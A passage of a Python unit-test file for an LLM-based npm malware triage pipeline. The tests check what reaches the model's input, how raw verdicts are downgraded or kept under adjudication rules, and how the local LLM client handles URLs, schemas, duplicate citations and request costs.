            "root": "/workspace/data/extracted/npm_malicious_intent_x",
            "inventory": {"a": 1},
        },
    }

    visible = model_input(value)
    encoded = json.dumps(visible, ensure_ascii=False)

    artifact_visible = visible["artifact"]
    assert isinstance(artifact_visible, dict)
    assert set(artifact_visible) <= MODEL_ARTIFACT_FIELDS
    assert "package" in artifact_visible
    for leaked in ("malicious_intent", "import_bundle", "samples-run1", "adopted_extraction"):
        assert leaked not in encoded, leaked


def test_the_queue_priority_never_reaches_the_model() -> None:
    # The poller scores registry metadata to order the queue; the score and its reasons
    # are not evidence and the model must not see them.
    value, _ = make_input()
    value.artifact.metadata_risk_score = 70
    value.artifact.priority_reasons = ["name_similar_to:react:+35", "first_release:+15"]

    value.artifact.metadata["collector_priority_details"] = {
        "schema_version": 1,
        "items": [{"after": "private-priority-marker"}],
    }
    visible = model_input(value)
    encoded = json.dumps(visible, ensure_ascii=False)

    artifact_visible = visible["artifact"]
    assert isinstance(artifact_visible, dict)
    assert "metadata_risk_score" not in artifact_visible
    assert "priority_reasons" not in artifact_visible
    assert "private-priority-marker" not in encoded
    assert "name_similar_to" not in encoded


def test_model_input_bounds_large_untrusted_payloads() -> None:
    value, signal = make_input()
    signal.payload = {
        "complete": False,
        "huge": "x" * 100_000,
        "items": ["y" * 1_000 for _ in range(100)],
    }

    visible = model_input(value)
    encoded = json.dumps(visible, ensure_ascii=False, separators=(",", ":"))
    input_policy = visible["input_policy"]
    sast_signals = visible["sast_signals"]

    assert isinstance(input_policy, dict)
    assert isinstance(sast_signals, dict)
    signals = sast_signals["signals"]
    assert isinstance(signals, list)
    first_signal = signals[0]
    assert isinstance(first_signal, dict)
    assert len(encoded) <= MAX_MODEL_INPUT_CHARS + 1_000
    assert input_policy["truncated_payload_items"] > 0
    assert first_signal["payload_truncated"] is True


def test_uncited_suspicious_is_finalized_as_insufficient_evidence() -> None:
    value, _ = make_input()
    raw = Verdict(
        artifact_id=value.artifact.artifact_id,
        label=VerdictLabel.SUSPICIOUS,
        risk_score=0.7,
        confidence=0.0,
        rationale="A risk might exist, but no evidence was cited.",
        evidence_signal_ids=[],
        producer=ProducerInfo(name="fixture-llm", version="1.0.0"),
        model_name="fixture",
    )

    final, records = apply_verified_adjudication_with_records(value, raw)

    assert raw.label is VerdictLabel.SUSPICIOUS
    assert final.label is VerdictLabel.INSUFFICIENT_EVIDENCE
    assert records[0].rule_id == "UNCITED_SUSPICIOUS_TO_INSUFFICIENT_EVIDENCE"
    assert records[0].before_label is VerdictLabel.SUSPICIOUS


def test_unverified_malicious_is_not_allowed_as_final_verdict() -> None:
    value, signal = make_input()
    raw = Verdict(
        artifact_id=value.artifact.artifact_id,
        label=VerdictLabel.MALICIOUS,
        risk_score=1.0,
        confidence=0.9,
        rationale="A single synthetic signal was treated as a complete chain.",
        evidence_signal_ids=[signal.signal_id],
        producer=ProducerInfo(name="fixture-llm", version="1.0.0"),
        model_name="fixture",
    )

    final, records = apply_verified_adjudication_with_records(value, raw)

    assert final.label is VerdictLabel.SUSPICIOUS
    assert records[0].rule_id == "UNVERIFIED_MALICIOUS_DOWNGRADE"


def test_zero_confidence_suspicious_with_evidence_is_insufficient() -> None:
    value, signal = make_input()
    raw = Verdict(
        artifact_id=value.artifact.artifact_id,
        label=VerdictLabel.SUSPICIOUS,
        risk_score=0.5,
        confidence=0.0,
        rationale="The cited indicator might matter, but confidence is zero.",
        evidence_signal_ids=[signal.signal_id],
        producer=ProducerInfo(name="fixture-llm", version="1.0.0"),
        model_name="fixture",
    )

    final, records = apply_verified_adjudication_with_records(value, raw)

    assert final.label is VerdictLabel.INSUFFICIENT_EVIDENCE
    assert records[0].rule_id == "LOW_CONFIDENCE_SUSPICIOUS_TO_INSUFFICIENT_EVIDENCE"


def test_grounded_legitimate_context_can_be_finalized_as_benign() -> None:
    value, signal = make_input()
    signal.payload = {"tier": "context", "entry_point": "development"}
    raw = Verdict(
        artifact_id=value.artifact.artifact_id,
        label=VerdictLabel.SUSPICIOUS,
        risk_score=0.4,
        confidence=0.8,
        rationale="This is expected development-only test behavior with a legitimate purpose.",
        evidence_signal_ids=[signal.signal_id],
        producer=ProducerInfo(name="fixture-llm", version="1.0.0"),
        model_name="fixture",
    )

    final, records = apply_verified_adjudication_with_records(value, raw)

    assert final.label is VerdictLabel.BENIGN
    assert records[0].rule_id == "GROUNDED_LEGITIMATE_CONTEXT_TO_BENIGN"


def test_low_probability_score_no_longer_confirms_benign() -> None:
    """Removed in v13. That path could confirm malicious packages benign on a low score
    alone. A low-probability suspicious verdict stays suspicious.
    """

    value, signal = make_input()
    raw = Verdict(
        artifact_id=value.artifact.artifact_id,
        label=VerdictLabel.SUSPICIOUS,
        risk_score=0.5,
        confidence=0.4,
        rationale="The install script writes a temporary file.",
        evidence_signal_ids=[signal.signal_id],
        producer=ProducerInfo(name="fixture-llm", version="1.0.0"),
        model_name="fixture",
        probability_score=0.05,
    )

    final, records = apply_verified_adjudication_with_records(value, raw)

    assert final.label is VerdictLabel.SUSPICIOUS
    assert not any(
        record.rule_id
        in {
            "LOW_PROBABILITY_SCORE_SUSPICIOUS_TO_BENIGN",
            "NEAR_THRESHOLD_PROBABILITY_TO_INSUFFICIENT_EVIDENCE",
        }
        for record in records
    )


def test_high_probability_score_raises_priority_without_escalating_label() -> None:
    value, signal = make_input()
    raw = Verdict(
        artifact_id=value.artifact.artifact_id,
        label=VerdictLabel.SUSPICIOUS,
        risk_score=0.4,
        confidence=0.3,
        rationale="The install script writes a temporary file.",
        evidence_signal_ids=[signal.signal_id],
        producer=ProducerInfo(name="fixture-llm", version="1.0.0"),
        model_name="fixture",
        probability_score=0.95,
    )

    final, records = apply_verified_adjudication_with_records(value, raw)

    assert final.label is VerdictLabel.SUSPICIOUS
    # Raised for priority, then held below the verified-malicious floor (v35).
    assert final.risk_score == 0.89
    assert final.probability_score == 0.95
    assert final.confidence >= 0.6
    assert records[0].rule_id == "HIGH_PROBABILITY_SCORE_SUSPICIOUS_PRIORITY"
    assert records[1].rule_id == "SUSPICIOUS_RISK_BELOW_VERIFIED_MALICIOUS"
    assert records[0].before_label is VerdictLabel.SUSPICIOUS
    assert records[0].after_label is VerdictLabel.SUSPICIOUS


def test_missing_probability_score_leaves_suspicious_verdict_unchanged() -> None:
    value, signal = make_input()
    raw = Verdict(
        artifact_id=value.artifact.artifact_id,
        label=VerdictLabel.SUSPICIOUS,
        risk_score=0.5,
        confidence=0.4,
        rationale="The install script writes a temporary file.",
        evidence_signal_ids=[signal.signal_id],
        producer=ProducerInfo(name="fixture-llm", version="1.0.0"),
        model_name="fixture",
    )

    final, records = apply_verified_adjudication_with_records(value, raw)

    assert raw.probability_score is None
    assert final.label is VerdictLabel.SUSPICIOUS
    assert records == []


def test_model_input_adds_context_and_bounded_excerpts() -> None:
    value, signal = make_input()
    signal.payload = {"tier": "context", "entry_point": "development", "complete": False}
    signal.evidence[0].excerpt = "x" * (MAX_EXCERPT_CHARS + 20)

    visible = model_input(value)
    sast_visible = visible["sast_signals"]
    assert isinstance(sast_visible, dict)
    visible_signals = sast_visible["signals"]
    assert isinstance(visible_signals, list)
    visible_signal = visible_signals[0]
    assert isinstance(visible_signal, dict)

    assert visible_signal["analysis_context"]["development_only"] is True
    assert visible_signal["evidence"][0]["excerpt"].endswith("…")
    input_policy = visible["input_policy"]
    assert isinstance(input_policy, dict)
    assert input_policy["truncated_excerpts"] == 1


def test_no_probability_score_ever_confirms_benign() -> None:
    # v13 removed the probability-only benign path entirely. No score on the scale
    # may confirm benign on the score alone.
    def raw_with(score: float) -> tuple[LlmInput, Verdict]:
        value, signal = make_input()
        return value, Verdict(
            artifact_id=value.artifact.artifact_id,
            label=VerdictLabel.SUSPICIOUS,
            risk_score=0.5,
            confidence=0.4,
            rationale="The install script writes a temporary file.",
            evidence_signal_ids=[signal.signal_id],
            producer=ProducerInfo(name="fixture-llm", version="1.0.0"),
            model_name="fixture",
            probability_score=score,
        )

    for score in (0.05, 0.155, 0.297, 0.395, 0.39, 0.44, 0.45, 0.560, 0.666, 0.673):
        value, raw = raw_with(score)
        final, records = apply_verified_adjudication_with_records(value, raw)
        assert final.label is VerdictLabel.SUSPICIOUS, score
        assert not any(
            record.rule_id
            in {
                "LOW_PROBABILITY_SCORE_SUSPICIOUS_TO_BENIGN",
                "NEAR_THRESHOLD_PROBABILITY_TO_INSUFFICIENT_EVIDENCE",
            }
            for record in records
        ), score


def test_uncited_suspicious_never_reaches_low_probability_benign() -> None:
    # An uncited suspicious verdict must resolve to insufficient evidence before the
    # probability branch can see it, so a low score can never flip it to benign. Note
    # what this no longer covers: typosquats used to reach here because they had no
    # signals at all, but `typosquat-name` gives them one to cite, and a typosquat
    # can pass this guard and be confirmed benign at a middling score. The
    # threshold, not this rule, is what stops that -- see the boundary test above.
    value, _ = make_input()
    raw = Verdict(
        artifact_id=value.artifact.artifact_id,
        label=VerdictLabel.SUSPICIOUS,
        risk_score=0.5,
        confidence=0.4,
        rationale="Suspicious name, nothing else observed.",
        evidence_signal_ids=[],
        producer=ProducerInfo(name="fixture-llm", version="1.0.0"),
        model_name="fixture",
        probability_score=0.05,
    )

    final, records = apply_verified_adjudication_with_records(value, raw)

    assert final.label is VerdictLabel.INSUFFICIENT_EVIDENCE
    assert records[0].rule_id == "UNCITED_SUSPICIOUS_TO_INSUFFICIENT_EVIDENCE"


@pytest.mark.parametrize(
    "base_url",
    [
        "http://127.0.0.1:8000",
        "http://127.0.0.1:8000/",
        "http://127.0.0.1:8000/v1",
        "http://127.0.0.1:8000/v1/",
    ],
)
def test_a_base_url_written_with_v1_is_the_same_server(base_url: str) -> None:
    # vLLM and hosted GPU services write the endpoint with /v1 on it; requests append /v1/... again.
    config = LocalLlmConfig(base_url=base_url, model="fixture-model")
    plain = LocalLlmConfig(base_url="http://127.0.0.1:8000", model="fixture-model")

    assert config.normalized_base_url == "http://127.0.0.1:8000"
    assert config.config_hash == plain.config_hash


def test_requests_name_themselves(monkeypatch: pytest.MonkeyPatch) -> None:
    # A hosted GPU pod can sit behind a proxy that refuses urllib's default agent with 403,
    # which is indistinguishable from a model that would not answer.
    seen: dict[str, str] = {}

    class _Response:
        def __enter__(self):
            return self

        def __exit__(self, *args):
            return False

        def read(self):
            return b'{"choices": []}'

    def fake_urlopen(request, timeout=None):
        seen.update(request.headers)
        return _Response()

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    client = LocalLlmClient(LocalLlmConfig(base_url="http://127.0.0.1:8080", model="fixture-model"))
    client._post_json({"messages": []})

    assert seen.get("User-agent") == local_module.USER_AGENT


def test_the_response_schema_uses_no_keyword_the_servers_reject() -> None:
    """vLLM's grammar backend implements a subset of JSON Schema.

    `uniqueItems` cost every verdict in the first cloud run: the server answered
    `Grammar error: Unimplemented keys: ["uniqueItems"]` with HTTP 400, so the analysis
    worker produced no verdicts at all. Uniqueness is enforced where it always was --
    the parse deduplicates -- so the keyword bought nothing and broke the request.
    """

    serialized = json.dumps(RESPONSE_SCHEMA)

    for unsupported in ("uniqueItems", "patternProperties", "$ref", "allOf", "oneOf"):
        assert unsupported not in serialized


def test_duplicate_citations_are_collapsed_by_the_parse(monkeypatch: pytest.MonkeyPatch) -> None:
    """The guarantee the schema keyword used to claim, kept where it belongs."""

    value, signal = make_input()
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: completion(
            {
                "label": "suspicious",
                "risk_score": 0.5,
                "confidence": 0.5,
                "rationale": "Cited the same signal twice on purpose.",
                "evidence_signal_ids": [str(signal.signal_id), str(signal.signal_id)],
            }
        ),
    )

    verdict = LocalLlmClient(
        LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model")
    ).decide_raw(value)

    assert verdict.evidence_signal_ids == [signal.signal_id]


def test_viewer_attachments_do_not_change_model_input_or_semantic_tags():
    from hyena_contracts import DAST_DETAILS_KEY
    from hyena_llm.semantic import model_input, semantic_views

    value, signal = make_input()
    before_input = model_input(value)
    before_views = semantic_views(value)
    signal.payload["rule_source_snapshot"] = {"data": "DISPLAY_ONLY_IMPLEMENTATION"}
    signal.payload["code_contexts"] = [{"excerpt": "DISPLAY_ONLY_CONTEXT"}]
    signal.payload["code_context_unavailable"] = [{"reason": "missing_file"}]
    signal.payload["rule_origin"] = [{"file": "DISPLAY_ONLY_ORIGIN.py", "line": 99}]
    signal.payload[DAST_DETAILS_KEY] = {
        "artifact_id": str(value.artifact.artifact_id),
        "ecosystem": "npm",
        "source_run_id": "run-2026-01",
        "bundle_run_id": str(value.dast_signals.run_id),
        "sections": {"process": {"status": "available", "data": {"commands": []}}},
    }
    assert model_input(value) == before_input
    assert semantic_views(value) == before_views
    assert "rule_source_snapshot" in signal.payload
    assert DAST_DETAILS_KEY in signal.payload


def test_the_verdict_records_what_its_requests_cost(monkeypatch: pytest.MonkeyPatch) -> None:
    """Without a record, a slow model stage cannot be attributed to the input or to the server.
    The verdict now carries the seconds the requests took
    and the tokens the server counted, summed over a retry."""

    value, signal = make_input()
    calls = 0

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        del request, timeout
        nonlocal calls
        calls += 1
        if calls == 1:
            return _truncated_completion()
        body = {
            "choices": [
                {
                    "message": {
                        "content": json.dumps(
                            {
                                "label": "suspicious",
                                "risk_score": 0.6,
                                "confidence": 0.6,
                                "rationale": "The install script writes a temporary file.",
                                "evidence_signal_ids": [str(signal.signal_id)],
                            }
                        )
                    },
                    "finish_reason": "stop",
                }
            ],
            "usage": {"prompt_tokens": 1200, "completion_tokens": 80},
        }
        return FakeResponse(json.dumps(body).encode())

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    config = LocalLlmConfig(base_url="http://127.0.0.1:8080", model="fixture-model")

    verdict = LocalLlmClient(config).decide_raw(value)

    assert calls == 2
    assert verdict.request_seconds is not None and verdict.request_seconds >= 0
    assert verdict.prompt_tokens == 1200  # the truncated first answer carried no usage
    assert verdict.completion_tokens == 80
